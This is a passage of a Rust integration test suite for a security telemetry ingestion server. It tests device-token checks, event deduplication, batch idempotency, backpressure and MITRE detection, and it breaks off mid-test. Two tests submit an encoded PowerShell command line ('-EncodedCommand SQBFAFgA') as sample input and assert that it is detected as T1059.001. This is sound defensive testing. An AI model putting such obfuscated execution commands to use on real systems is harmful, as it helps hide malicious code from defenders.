use std::collections::{HashMap, HashSet};
use std::future::Future;
use std::pin::Pin;
use std::sync::{Arc, Mutex};

use async_trait::async_trait;
use axum::body::Body;
use axum::http::{Request, StatusCode};
use chrono::{DateTime, Utc};
use http_body_util::BodyExt;
use sentineltwin_api_contracts::WATCHED_EVENT_IDS;
use sentineltwin_domain::{
    AuditLogEntry, BatchIngestOutcome, Device, DeviceTrustStatus, Organization,
    SingleIngestOutcome, TelemetryEventRecord, User,
};
use sentineltwin_ingestion::{
    EvaluationSummary, IngestionConfig, IngestionQueue, IntelligenceEvaluator,
    PyO3IntelligenceEvaluator,
};
use sentineltwin_server::app::{build_router, AppState};
use sentineltwin_server::auth::tokens::sha256_hex;
use sentineltwin_server::config::Settings;
use sentineltwin_server::routes::health::{DatabaseStatus, ReadinessChecker};
use sentineltwin_storage::repositories::{
    AuditRepository, DeviceRepository, OrganizationRepository, TelemetryRepository, UserRepository,
};
use sentineltwin_storage::StorageError;
use serde_json::{json, Value};
use tower::ServiceExt;
use uuid::Uuid;

#[derive(Default)]
struct InMemoryTelemetryStore {
    devices: Mutex<Vec<Device>>,
    events: Mutex<Vec<TelemetryEventRecord>>,
    dedup_keys: Mutex<HashSet<(String, String, i64)>>,
    processed_batches: Mutex<HashSet<(Uuid, String)>>,
}

struct MockReady;
impl ReadinessChecker for MockReady {
    fn check_database(&self) -> Pin<Box<dyn Future<Output = DatabaseStatus> + Send + '_>> {
        Box::pin(async {
            DatabaseStatus {
                connected: true,
                dialect: "postgresql",
                error: None,
            }
        })
    }
}

#[async_trait]
impl OrganizationRepository for InMemoryTelemetryStore {
    async fn count_all(&self) -> Result<i64, StorageError> {
        Ok(1)
    }
    async fn find_by_enrollment_key_hash(&self, _: &str) -> Result<Option<Organization>, StorageError> {
        Ok(None)
    }
    async fn create(&self, _: &Organization) -> Result<(), StorageError> {
        Ok(())
    }
}

#[async_trait]
impl UserRepository for InMemoryTelemetryStore {
    async fn find_by_email(&self, _: &str) -> Result<Option<User>, StorageError> {
        Ok(None)
    }
    async fn find_by_id_in_org(&self, _: Uuid, _: Uuid) -> Result<Option<User>, StorageError> {
        Ok(None)
    }
    async fn create(&self, _: &User) -> Result<(), StorageError> {
        Ok(())
    }
}

#[async_trait]
impl DeviceRepository for InMemoryTelemetryStore {
    async fn list_by_org(&self, org_id: Uuid) -> Result<Vec<Device>, StorageError> {
        Ok(self
            .devices
            .lock()
            .unwrap()
            .iter()
            .filter(|d| d.org_id == org_id)
            .cloned()
            .collect())
    }
    async fn find_by_id_for_auth(&self, device_id: &str) -> Result<Option<Device>, StorageError> {
        Ok(self
            .devices
            .lock()
            .unwrap()
            .iter()
            .find(|d| d.id == device_id)
            .cloned())
    }
    async fn find_by_id_in_org(
        &self,
        device_id: &str,
        org_id: Uuid,
    ) -> Result<Option<Device>, StorageError> {
        Ok(self
            .devices
            .lock()
            .unwrap()
            .iter()
            .find(|d| d.id == device_id && d.org_id == org_id)
            .cloned())
    }
    async fn upsert_pending_registration(&self, device: &Device) -> Result<(), StorageError> {
        self.devices.lock().unwrap().push(device.clone());
        Ok(())
    }
    async fn touch_last_seen_in_org(
        &self,
        device_id: &str,
        org_id: Uuid,
        now: DateTime<Utc>,
    ) -> Result<(), StorageError> {
        if let Some(d) = self
            .devices
            .lock()
            .unwrap()
            .iter_mut()
            .find(|d| d.id == device_id && d.org_id == org_id)
        {
            d.last_seen = Some(now);
        }
        Ok(())
    }
    async fn update_trust_status_in_org(
        &self,
        _: &str,
        _: Uuid,
        _: DeviceTrustStatus,
        _: Option<&str>,
        _: DateTime<Utc>,
    ) -> Result<Option<Device>, StorageError> {
        Ok(None)
    }
    async fn rotate_token_in_org(
        &self,
        _: &str,
        _: Uuid,
        _: &str,
        _: DateTime<Utc>,
    ) -> Result<Option<Device>, StorageError> {
        Ok(None)
    }
}

#[async_trait]
impl AuditRepository for InMemoryTelemetryStore {
    async fn record(&self, _: &AuditLogEntry) -> Result<(), StorageError> {
        Ok(())
    }
}

#[async_trait]
impl TelemetryRepository for InMemoryTelemetryStore {
    async fn ingest_single(
        &self,
        event: &TelemetryEventRecord,
    ) -> Result<SingleIngestOutcome, StorageError> {
        if let Some(rec_id) = event.record_id {
            let mut keys = self.dedup_keys.lock().unwrap();
            let key = (event.device_id.clone(), event.channel.clone(), rec_id);
            if !keys.insert(key) {
                return Ok(SingleIngestOutcome::DuplicateIgnored);
            }
        }
        self.events.lock().unwrap().push(event.clone());
        Ok(SingleIngestOutcome::Ingested)
    }

    async fn ingest_batch(
        &self,
        org_id: Uuid,
        _device_id: &str,
        batch_id: &str,
        _transport: &str,
        events: &[TelemetryEventRecord],
        _now: DateTime<Utc>,
    ) -> Result<BatchIngestOutcome, StorageError> {
        {
            let batches = self.processed_batches.lock().unwrap();
            if batches.contains(&(org_id, batch_id.to_string())) {
                return Ok(BatchIngestOutcome {
                    duplicate_batch: true,
                    processed_events: 0,
                    duplicate_events: 0,
                    total_events: events.len(),
                    ingested_indices: Vec::new(),
                });
            }
        }

        let mut processed = 0usize;
        let mut duplicates = 0usize;
        let mut ingested_indices = Vec::new();
        for (idx, ev) in events.iter().enumerate() {
            match self.ingest_single(ev).await? {
                SingleIngestOutcome::Ingested => {
                    processed += 1;
                    ingested_indices.push(idx);
                }
                SingleIngestOutcome::DuplicateIgnored => duplicates += 1,
            }
        }
        self.processed_batches
            .lock()
            .unwrap()
            .insert((org_id, batch_id.to_string()));

        Ok(BatchIngestOutcome {
            duplicate_batch: false,
            processed_events: processed,
            duplicate_events: duplicates,
            total_events: events.len(),
            ingested_indices,
        })
    }
}

fn seed_device(store: &InMemoryTelemetryStore, id: &str, status: DeviceTrustStatus, token: &str) {
    let now = Utc::now();
    store.devices.lock().unwrap().push(Device {
        id: id.to_string(),
        org_id: Uuid::new_v4(),
        hostname: format!("HOST-{id}"),
        os: "Windows".to_string(),
        source_ip: Some("192.168.1.50".to_string()),
        auth_status: status,
        sensor_token_hash: Some(sha256_hex(token)),
        token_version: 1,
        last_seen: None,
        created_at: now,
        updated_at: now,
    });
}

fn sample_event(device_id: &str, event_id: i32, record_id: i64) -> Value {
    json!({
        "timestamp": "2026-11-29T12:00:00+00:00",
        "event_timestamp": "2026-11-29T12:00:00+00:00",
        "channel": "Security",
        "source": "Security",
        "event_id": event_id,
        "record_id": record_id,
        "event_type": "logon",
        "hostname": "HOST-DEV-1",
        "computer": "HOST-DEV-1",
        "device_id": device_id,
        "username": "Administrator",
        "process_name": "svchost.exe",
        "command_line": "",
        "source_ip": "192.168.1.50"
    })
}

fn build_ingestion_app(
    store: Arc<InMemoryTelemetryStore>,
    settings: Settings,
) -> (axum::Router, sentineltwin_ingestion::IngestionSupervisor) {
    let (queue, supervisor) = IngestionQueue::start(
        settings.ingestion,
        store.clone(),
        store.clone(),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store,
        queue,
    ));
    (build_router(state), supervisor)
}

#[tokio::test]
async fn legacy_health_and_sensor_token_trust_enforcement() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-AUTH", DeviceTrustStatus::Authorized, "st-tok-auth");
    seed_device(&store, "DEV-PEND", DeviceTrustStatus::Pending, "st-tok-pend");
    seed_device(&store, "DEV-REV", DeviceTrustStatus::Revoked, "st-tok-rev");

    let settings = Settings::from_map(&HashMap::new()).unwrap();
    let (app, supervisor) = build_ingestion_app(store, settings);

    // GET /api/health
    let health = app
        .clone()
        .oneshot(Request::builder().uri("/api/health").body(Body::empty()).unwrap())
        .await
        .unwrap();
    assert_eq!(health.status(), StatusCode::OK);
    let hjson: Value =
        serde_json::from_slice(&health.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(hjson["status"], "ok");
    assert_eq!(hjson["service"], "sentineltwin");

    // Missing token -> 401
    let no_tok = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-AUTH")
                .body(Body::from(sample_event("DEV-AUTH", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(no_tok.status(), StatusCode::UNAUTHORIZED);

    // Wrong token (no global fallback) -> 401
    let bad_tok = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-AUTH")
                .header("x-sensor-token", "wrong-token")
                .body(Body::from(sample_event("DEV-AUTH", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(bad_tok.status(), StatusCode::UNAUTHORIZED);

    // PENDING device -> 403
    let pend = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-PEND")
                .header("x-sensor-token", "st-tok-pend")
                .body(Body::from(sample_event("DEV-PEND", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(pend.status(), StatusCode::FORBIDDEN);

    // REVOKED device -> 403
    let rev = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-REV")
                .header("x-sensor-token", "st-tok-rev")
                .body(Body::from(sample_event("DEV-REV", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(rev.status(), StatusCode::FORBIDDEN);

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn watched_event_ids_and_deduplication_and_batch_idempotency() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-1", DeviceTrustStatus::Authorized, "st-tok-1");
    let settings = Settings::from_map(&HashMap::new()).unwrap();
    let (app, supervisor) = build_ingestion_app(store.clone(), settings);

    // Reject unlisted Event ID 4738 with 400 on both legacy and v1 routes
    for uri in ["/api/events", "/api/v1/events"] {
        let bad_eid = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri(uri)
                    .header("content-type", "application/json")
                    .header("x-device-id", "DEV-1")
                    .header("x-sensor-token", "st-tok-1")
                    .body(Body::from(sample_event("DEV-1", 4738, 99).to_string()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(bad_eid.status(), StatusCode::BAD_REQUEST);
    }

    // All 15 watched Event IDs accepted
    for (idx, eid) in WATCHED_EVENT_IDS.iter().enumerate() {
        let ok = app
            .clone()
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/events")
                    .header("content-type", "application/json")
                    .header("x-device-id", "DEV-1")
                    .header("x-sensor-token", "st-tok-1")
                    .header("x-transport-mode", "DIRECT")
                    .body(Body::from(
                        sample_event("DEV-1", *eid, 100 + idx as i64).to_string(),
                    ))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(ok.status(), StatusCode::CREATED);
    }

    // Duplicate (device_id, channel, record_id) -> 409 Conflict
    let dup = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-1")
                .header("x-sensor-token", "st-tok-1")
                .body(Body::from(sample_event("DEV-1", 4624, 100).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(dup.status(), StatusCode::CONFLICT);

    // Batch ingestion -> 201 processed (1 new + 1 duplicate event)
    let batch_body = json!({
        "batch_id": "offline-DEV-1-001",
        "device_id": "DEV-1",
        "transport": "DIRECT",
        "events": [
            sample_event("DEV-1", 4624, 100),
            sample_event("DEV-1", 4688, 200)
        ]
    });
    let batch_ok = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-1")
                .header("x-sensor-token", "st-tok-1")
                .body(Body::from(batch_body.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(batch_ok.status(), StatusCode::CREATED);
    let bjson: Value =
        serde_json::from_slice(&batch_ok.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(bjson["status"], "processed");
    assert_eq!(bjson["processed_events"], 1);
    assert_eq!(bjson["duplicate_events"], 1);
    assert_eq!(bjson["total_events"], 2);

    // Repeat same batch_id -> 200 duplicate_ignored
    let batch_dup = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-1")
                .header("x-sensor-token", "st-tok-1")
                .body(Body::from(batch_body.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(batch_dup.status(), StatusCode::OK);
    let bdup_json: Value =
        serde_json::from_slice(&batch_dup.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(bdup_json["status"], "duplicate_ignored");

    drop(app);
    supervisor.shutdown().await;
    assert_eq!(store.events.lock().unwrap().len(), 16);
}

#[tokio::test]
async fn queue_saturation_returns_503_backpressure_and_payload_limits_enforced() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-1", DeviceTrustStatus::Authorized, "st-tok-1");

    let mut vars = HashMap::new();
    vars.insert("MAX_EVENT_PAYLOAD_BYTES".to_string(), "64".to_string());
    let settings = Settings::from_map(&vars).unwrap();

    // Unsupervised queue of capacity 1 to deterministically trigger QueueFull -> 503
    let (queue, _rx) = IngestionQueue::new_unsupervised_for_test(1);
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue.clone(),
    ));
    let app = build_router(state);

    // Payload exceeding 64 bytes -> 413 Payload Too Large
    let too_big = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-1")
                .header("x-sensor-token", "st-tok-1")
                .body(Body::from(sample_event("DEV-1", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(too_big.status(), StatusCode::PAYLOAD_TOO_LARGE);

    // Reconfigure with normal byte limit, fill capacity=1 queue, second request -> 503
    let settings_ok = Settings::from_map(&HashMap::new()).unwrap();
    let state_sat = Arc::new(AppState::with_ingestion(
        settings_ok,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store,
        queue.clone(),
    ));
    let app_sat = build_router(state_sat);

    // Fill the single slot without awaiting its completion
    let _pending_rx = queue
        .try_enqueue_single(TelemetryEventRecord {
            id: Uuid::new_v4(),
            org_id: Uuid::new_v4(),
            device_id: "DEV-1".to_string(),
            channel: "Security".to_string(),
            record_id: Some(1),
            event_id: 4624,
            event_timestamp: Utc::now(),
            source: None,
            event_type: None,
            hostname: None,
            username: None,
            process_name: None,
            command_line: None,
            source_ip: None,
            transport: "DIRECT".to_string(),
            raw_payload: json!({}),
            ingested_at: Utc::now(),
        })
        .unwrap();

    let saturated = app_sat
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/v1/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-1")
                .header("x-sensor-token", "st-tok-1")
                .body(Body::from(sample_event("DEV-1", 4624, 2).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(saturated.status(), StatusCode::SERVICE_UNAVAILABLE);
}

#[tokio::test]
async fn worker_supervisor_graceful_shutdown_drains_queued_events() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    let (queue, supervisor) = IngestionQueue::start(
        IngestionConfig {
            queue_capacity: 16,
            worker_count: 2,
            max_batch_events: 500,
            max_event_payload_bytes: 1_048_576,
            ..IngestionConfig::default()
        },
        store.clone(),
        store.clone(),
    );

    let mut receivers = Vec::new();
    for i in 0..5 {
        let rx = queue
            .try_enqueue_single(TelemetryEventRecord {
                id: Uuid::new_v4(),
                org_id: Uuid::new_v4(),
                device_id: "DEV-SHUTDOWN".to_string(),
                channel: "Security".to_string(),
                record_id: Some(i),
                event_id: 4624,
                event_timestamp: Utc::now(),
                source: None,
                event_type: None,
                hostname: None,
                username: None,
                process_name: None,
                command_line: None,
                source_ip: None,
                transport: "DIRECT".to_string(),
                raw_payload: json!({}),
                ingested_at: Utc::now(),
            })
            .unwrap();
        receivers.push(rx);
    }

    drop(queue);
    supervisor.shutdown().await;

    for rx in receivers {
        let outcome = rx.await.unwrap().unwrap();
        assert!(matches!(
            outcome,
            sentineltwin_ingestion::JobOutcome::Single(SingleIngestOutcome::Ingested)
        ));
    }
    assert_eq!(store.events.lock().unwrap().len(), 5);
}

#[tokio::test]
async fn device_id_consistency_checks_matching_mismatched_and_missing_ids() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-A", DeviceTrustStatus::Authorized, "st-tok-a");
    seed_device(&store, "DEV-B", DeviceTrustStatus::Authorized, "st-tok-b");

    let settings = Settings::from_map(&HashMap::new()).unwrap();
    let (app, supervisor) = build_ingestion_app(store, settings);

    // 1. Matching header & body -> 201
    let ok_match = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-A")
                .header("x-sensor-token", "st-tok-a")
                .body(Body::from(sample_event("DEV-A", 4624, 1).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(ok_match.status(), StatusCode::CREATED);

    // 2. Mismatched header & body on /api/events -> 400 DEVICE_ID_MISMATCH
    let mismatch_single = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-A")
                .header("x-sensor-token", "st-tok-a")
                .body(Body::from(sample_event("DEV-B", 4624, 2).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(mismatch_single.status(), StatusCode::BAD_REQUEST);

    // 3. Mismatched header & body on /api/events/batch -> 400 DEVICE_ID_MISMATCH
    let mismatch_batch = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-A")
                .header("x-sensor-token", "st-tok-a")
                .body(Body::from(
                    json!({
                        "batch_id": "b-mismatch",
                        "device_id": "DEV-B",
                        "events": [sample_event("DEV-B", 4624, 3)]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(mismatch_batch.status(), StatusCode::BAD_REQUEST);

    // 4. Body device_id omitted, header X-Device-Id present -> 201
    let header_only = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-A")
                .header("x-sensor-token", "st-tok-a")
                .body(Body::from(
                    json!({ "event_id": 4624, "record_id": 4, "channel": "Security" }).to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(header_only.status(), StatusCode::CREATED);

    // 5. Both header and body device_id missing -> 400 MISSING_DEVICE_ID
    let both_missing = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-sensor-token", "st-tok-a")
                .body(Body::from(
                    json!({ "event_id": 4624, "record_id": 5, "channel": "Security" }).to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(both_missing.status(), StatusCode::BAD_REQUEST);

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn batch_idempotency_is_tenant_scoped_across_organizations() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    // seed_device assigns distinct org_ids to DEV-ORG1 and DEV-ORG2
    seed_device(&store, "DEV-ORG1", DeviceTrustStatus::Authorized, "st-tok-org1");
    seed_device(&store, "DEV-ORG2", DeviceTrustStatus::Authorized, "st-tok-org2");

    let settings = Settings::from_map(&HashMap::new()).unwrap();
    let (app, supervisor) = build_ingestion_app(store, settings);

    let shared_batch_id = "shared-batch-001";

    // Org 1 submits shared_batch_id -> 201 processed
    let org1_first = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-ORG1")
                .header("x-sensor-token", "st-tok-org1")
                .body(Body::from(
                    json!({
                        "batch_id": shared_batch_id,
                        "device_id": "DEV-ORG1",
                        "transport": "DIRECT",
                        "events": [sample_event("DEV-ORG1", 4624, 10)]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(org1_first.status(), StatusCode::CREATED);

    // Org 2 submits the exact same batch_id -> 201 processed (isolated by org_id)
    let org2_first = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-ORG2")
                .header("x-sensor-token", "st-tok-org2")
                .body(Body::from(
                    json!({
                        "batch_id": shared_batch_id,
                        "device_id": "DEV-ORG2",
                        "transport": "DIRECT",
                        "events": [sample_event("DEV-ORG2", 4624, 10)]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(org2_first.status(), StatusCode::CREATED);

    // Org 1 repeats shared_batch_id -> 200 duplicate_ignored
    let org1_repeat = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events/batch")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-ORG1")
                .header("x-sensor-token", "st-tok-org1")
                .body(Body::from(
                    json!({
                        "batch_id": shared_batch_id,
                        "device_id": "DEV-ORG1",
                        "transport": "DIRECT",
                        "events": [sample_event("DEV-ORG1", 4624, 10)]
                    })
                    .to_string(),
                ))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(org1_repeat.status(), StatusCode::OK);
    let rjson: Value = serde_json::from_slice(
        &org1_repeat.into_body().collect().await.unwrap().to_bytes(),
    )
    .unwrap();
    assert_eq!(rjson["status"], "duplicate_ignored");

    drop(app);
    supervisor.shutdown().await;
}

struct FailingEvaluator;

#[async_trait]
impl IntelligenceEvaluator for FailingEvaluator {
    async fn evaluate_event(
        &self,
        _event: &TelemetryEventRecord,
    ) -> Result<Option<EvaluationSummary>, String> {
        Err("simulated evaluator timeout".to_string())
    }
}

#[tokio::test]
async fn persist_first_preserves_telemetry_when_evaluator_fails_and_default_flag_is_false() {
    let default_settings = Settings::from_map(&HashMap::new()).unwrap();
    assert!(!default_settings.ingestion.enable_analytics_bridge);
    assert!(!default_settings.ingestion.use_native_mitre);

    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-PF", DeviceTrustStatus::Authorized, "st-tok-pf");

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        default_settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(FailingEvaluator),
        None,
    );
    let state = Arc::new(AppState::with_ingestion(
        default_settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-PF")
                .header("x-sensor-token", "st-tok-pf")
                .body(Body::from(sample_event("DEV-PF", 4688, 77).to_string()))
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(resp.status(), StatusCode::CREATED);
    assert_eq!(store.events.lock().unwrap().len(), 1);

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn pyo3_evaluator_observer_captures_mitre_and_risk_for_persisted_event() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-OBS", DeviceTrustStatus::Authorized, "st-tok-obs");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();
    assert!(settings.ingestion.enable_analytics_bridge);

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::new(bridge_pool)),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let ps_event = json!({
        "timestamp": "2026-12-02T10:00:00+00:00",
        "event_timestamp": "2026-12-02T10:00:00+00:00",
        "channel": "Security",
        "source": "Security",
        "event_id": 4688,
        "record_id": 88,
        "event_type": "process_creation",
        "hostname": "HOST-OBS",
        "computer": "HOST-OBS",
        "device_id": "DEV-OBS",
        "username": "Administrator",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgA",
        "source_ip": "127.0.0.1"
    });

    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-OBS")
                .header("x-sensor-token", "st-tok-obs")
                .body(Body::from(ps_event.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();

    assert_eq!(resp.status(), StatusCode::CREATED);
    assert_eq!(store.events.lock().unwrap().len(), 1);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 1);
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1059.001"));
        assert!(summaries[0].risk_score > 0);
    }

    drop(app);
    supervisor.shutdown().await;
}


#[tokio::test]
async fn native_mitre_toggle_works_with_persist_first_and_defaults_false() {
    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-NM", DeviceTrustStatus::Authorized, "st-tok-nm");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();
    assert!(settings.ingestion.use_native_mitre);

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

    let observed: Arc<Mutex<Vec<EvaluationSummary>>> = Arc::new(Mutex::new(Vec::new()));
    let observed_clone = observed.clone();
    let observer: sentineltwin_ingestion::EvaluationObserver = Arc::new(move |summary| {
        observed_clone.lock().unwrap().push(summary.clone());
    });

    let (queue, supervisor) = IngestionQueue::start_with_evaluator(
        settings.ingestion,
        store.clone(),
        store.clone(),
        Arc::new(PyO3IntelligenceEvaluator::with_native_mitre(
            bridge_pool,
            settings.ingestion.use_native_mitre,
        )),
        Some(observer),
    );
    let state = Arc::new(AppState::with_ingestion(
        settings,
        Arc::new(MockReady),
        store.clone(),
        store.clone(),
        store.clone(),
        store.clone(),
        queue,
    ));
    let app = build_router(state);

    let ps_event = json!({
        "event_id": 4688,
        "record_id": 99,
        "channel": "Security",
        "device_id": "DEV-NM",
        "process_name": "powershell.exe",
        "command_line": "powershell.exe -EncodedCommand SQBFAFgA"
    });

    let resp = app
        .clone()
        .oneshot(
            Request::builder()
                .method("POST")
                .uri("/api/events")
                .header("content-type", "application/json")
                .header("x-device-id", "DEV-NM")
                .header("x-sensor-token", "st-tok-nm")
                .body(Body::from(ps_event.to_string()))
                .unwrap(),
        )
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::CREATED);

    {
        let summaries = observed.lock().unwrap();
        assert_eq!(summaries.len(), 1);
        assert_eq!(summaries[0].mitre_technique_id.as_deref(), Some("T1059.001"));
        assert!(summaries[0].risk_score > 0);
    }

    drop(app);
    supervisor.shutdown().await;
}

#[tokio::test]
async fn native_risk_toggle_defaults_false_and_evaluates_when_enabled() {
    let default_settings = Settings::from_map(&HashMap::new()).unwrap();
    assert!(!default_settings.ingestion.enable_analytics_bridge);
    assert!(!default_settings.ingestion.use_native_mitre);
    assert!(!default_settings.ingestion.use_native_risk);

    let store = Arc::new(InMemoryTelemetryStore::default());
    seed_device(&store, "DEV-NR", DeviceTrustStatus::Authorized, "st-tok-nr");

    let mut vars = HashMap::new();
    vars.insert("INGEST_ENABLE_ANALYTICS_BRIDGE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_MITRE".to_string(), "true".to_string());
    vars.insert("INGEST_USE_NATIVE_RISK".to_string(), "true".to_string());
    let settings = Settings::from_map(&vars).unwrap();
    assert!(settings.ingestion.use_native_risk);

    let repo_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .unwrap()
        .parent()
        .unwrap()
        .to_path_buf();
    let bridge_pool = sentineltwin_analytics_bridge::AnalyticsBridgePool::new_with_timeout(
        repo_root,
        settings.ingestion.pyo3_max_concurrent_calls,
        std::time::Duration::from_millis(settings.ingestion.pyo3_call_timeout_ms),
    )
    .unwrap();

